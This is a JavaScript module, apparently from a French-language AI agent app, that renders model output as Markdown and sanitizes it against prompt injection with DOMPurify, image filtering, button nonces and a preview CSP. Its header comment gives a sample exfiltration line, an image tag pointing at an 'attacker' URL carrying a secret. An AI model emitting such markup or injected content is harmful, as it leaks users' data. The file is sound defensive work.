// Markdown rendering for agent output: highlight.js + DOMPurify sanitization.
//
// Model output can contain text copied from web pages (prompt injection), so it is treated as untrusted:
//  - only the tags and attributes Markdown produces are kept; no `style`, no forms, no iframes, so injected
//    HTML can't draw a fake login screen over the app or post anything;
//  - `class` keeps only highlight.js / code-block classes (no reuse of the app's full-screen CSS classes);
//  - images load only from this app (/api/image proxy, /static) or data: URLs. Any other image becomes a
//    link: an <img src="https://attacker/?q=secret"> would otherwise send data out just by being displayed;
//  - the code-block buttons (copy / live preview) carry a per-page secret, so buttons written by the model
//    or by a web page can't trigger them.
import { marked } from 'marked';
import hljs from 'highlight.js/lib/common';
import createDOMPurify from 'dompurify';

const randomNonce = () => {
  const bytes = new Uint8Array(12);
  globalThis.crypto.getRandomValues(bytes);
  return Array.from(bytes, (b) => b.toString(16).padStart(2, '0')).join('');
};

/** Secret marking the buttons this renderer created (checked by the click handler in App.jsx). */
export const CODE_ACTION_NONCE = randomNonce();

const escapeHtml = (s) =>
  String(s).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));

const renderer = new marked.Renderer();
renderer.code = function (codeObjOrStr, infostring) {
  let codeText = '';
  let lang = '';
  if (typeof codeObjOrStr === 'object' && codeObjOrStr !== null) {
    codeText = codeObjOrStr.text || '';
    lang = (codeObjOrStr.lang || '').trim().toLowerCase();
  } else {
    codeText = String(codeObjOrStr || '');
    lang = (infostring || '').trim().toLowerCase();
  }
  const validLang = lang && hljs.getLanguage(lang) ? lang : 'plaintext';
  const highlighted = hljs.highlight(codeText, { language: validLang }).value;
  const encoded = encodeURIComponent(codeText);
  const isPreviewable =
    ['html', 'xml', 'svg'].includes(lang) || codeText.includes('<!DOCTYPE html>') || codeText.includes('<html');
  const btn = (action, label, extra = '') =>
    `<button type="button" class="code-action-btn${extra}" data-action="${action}" data-code="${encoded}" data-vasco="${CODE_ACTION_NONCE}">${label}</button>`;

  return `
    <div class="code-block-wrapper">
      <div class="code-block-header">
        <span>${escapeHtml(lang || 'code')}</span>
        <div class="code-block-actions">
          ${isPreviewable ? btn('preview', '▶ Aperçu Live', ' preview-btn') : ''}
          ${btn('copy', '📋 Copier')}
        </div>
      </div>
      <pre><code class="hljs language-${validLang}">${highlighted}</code></pre>
    </div>`;
};
marked.setOptions({ renderer, breaks: true, gfm: true });

const ALLOWED_TAGS = [
  'a', 'abbr', 'b', 'blockquote', 'br', 'button', 'code', 'del', 'details', 'div', 'em', 'h1', 'h2', 'h3', 'h4',
  'h5', 'h6', 'hr', 'i', 'img', 'input', 'kbd', 'li', 'mark', 'ol', 'p', 'pre', 's', 'span', 'strong', 'sub',
  'summary', 'sup', 'table', 'tbody', 'td', 'tfoot', 'th', 'thead', 'tr', 'u', 'ul',
];
const ALLOWED_ATTR = [
  'href', 'title', 'alt', 'src', 'colspan', 'rowspan', 'align', 'dir', 'lang', 'start', 'open', 'type', 'checked',
  'disabled', 'class', 'data-action', 'data-code', 'data-vasco',
];
const SAFE_CLASS = /^(hljs(-[\w-]+)?|language-[\w+#.-]+|code-block-(wrapper|header|actions)|code-action-btn|preview-btn|task-list-item(-checkbox)?)$/;

function isAllowedImage(src) {
  if (!src) return false;
  if (/^data:image\/(png|jpe?g|gif|webp|svg\+xml);/i.test(src)) return true;
  if (src.startsWith('/') && !src.startsWith('//')) return true; // this app: /api/image, /static
  try {
    return typeof window !== 'undefined' && new URL(src, window.location.href).origin === window.location.origin;
  } catch {
    return false;
  }
}

let purify = null;

function getPurify() {
  if (purify) return purify;
  purify = createDOMPurify(window);
  purify.addHook('uponSanitizeAttribute', (node, data) => {
    if (data.attrName === 'class') {
      data.attrValue = data.attrValue.split(/\s+/).filter((c) => SAFE_CLASS.test(c)).join(' ');
      if (!data.attrValue) data.keepAttr = false;
    }
  });
  purify.addHook('afterSanitizeAttributes', (node) => {
    if (node.hasAttribute('data-action') && node.getAttribute('data-vasco') !== CODE_ACTION_NONCE) {
      node.removeAttribute('data-action'); // a button that only looks like ours: make it inert
      node.removeAttribute('data-code');
      node.removeAttribute('data-vasco');
    }
    if (node.tagName === 'A') {
      node.setAttribute('target', '_blank');
      node.setAttribute('rel', 'noopener noreferrer nofollow');
    } else if (node.tagName === 'INPUT') {
      if (node.getAttribute('type') !== 'checkbox') node.remove(); // only GFM task-list boxes
      else node.setAttribute('disabled', '');
    } else if (node.tagName === 'BUTTON') {
      node.setAttribute('type', 'button');
    } else if (node.tagName === 'IMG') {
      node.setAttribute('loading', 'lazy');
      node.setAttribute('referrerpolicy', 'no-referrer');
      if (!isAllowedImage(node.getAttribute('src'))) {
        node.setAttribute('data-external-src', node.getAttribute('src') || '');
        node.removeAttribute('src');
      }
    }
  });
  return purify;
}

export function renderMarkdown(text) {
  const html = marked.parse(text || '');
  const fragment = getPurify().sanitize(html, {
    ALLOWED_TAGS, ALLOWED_ATTR, ADD_ATTR: ['data-external-src', 'referrerpolicy', 'loading', 'target', 'rel'],
    ALLOW_DATA_ATTR: false, RETURN_DOM_FRAGMENT: true,
  });
  // External images become plain links: nothing is fetched unless the user clicks.
  for (const img of fragment.querySelectorAll('img[data-external-src]')) {
    const src = img.getAttribute('data-external-src');
    const link = window.document.createElement('a');
    link.textContent = `🖼 ${img.getAttribute('alt') || 'Image externe'}`;
    link.title = 'Image externe (non chargée automatiquement)';
    if (/^https?:\/\//i.test(src)) {
      link.href = src;
      link.target = '_blank';
      link.rel = 'noopener noreferrer nofollow';
    }
    img.replaceWith(link);
  }
  const box = window.document.createElement('div');
  box.appendChild(fragment);
  return box.innerHTML;
}

/** Live preview HTML (model-written code), locked down further by a Content-Security-Policy.
 * The iframe is sandboxed without same-origin access (no cookies, no app data) and without forms or popups;
 * the policy also blocks network requests from scripts (fetch/XHR/WebSocket) and nested frames. */
export const PREVIEW_CSP =
  "default-src 'none'; script-src 'unsafe-inline' 'unsafe-eval' https:; style-src 'unsafe-inline' https:; " +
  "img-src data: blob: https:; font-src data: https:; media-src data: blob: https:; connect-src 'none'; " +
  "form-action 'none'; frame-src 'none'; base-uri 'none'";

export function withPreviewCsp(html) {
  const meta = `<meta http-equiv="Content-Security-Policy" content="${PREVIEW_CSP}">`;
  const src = String(html || '');
  const head = /<head(\s[^>]*)?>/i; // not <header>
  const htmlTag = /<html(\s[^>]*)?>/i;
  if (head.test(src)) return src.replace(head, (m) => `${m}${meta}`);
  if (htmlTag.test(src)) return src.replace(htmlTag, (m) => `${m}<head>${meta}</head>`);
  return `<!DOCTYPE html><html><head>${meta}</head><body>${src}</body></html>`;
}
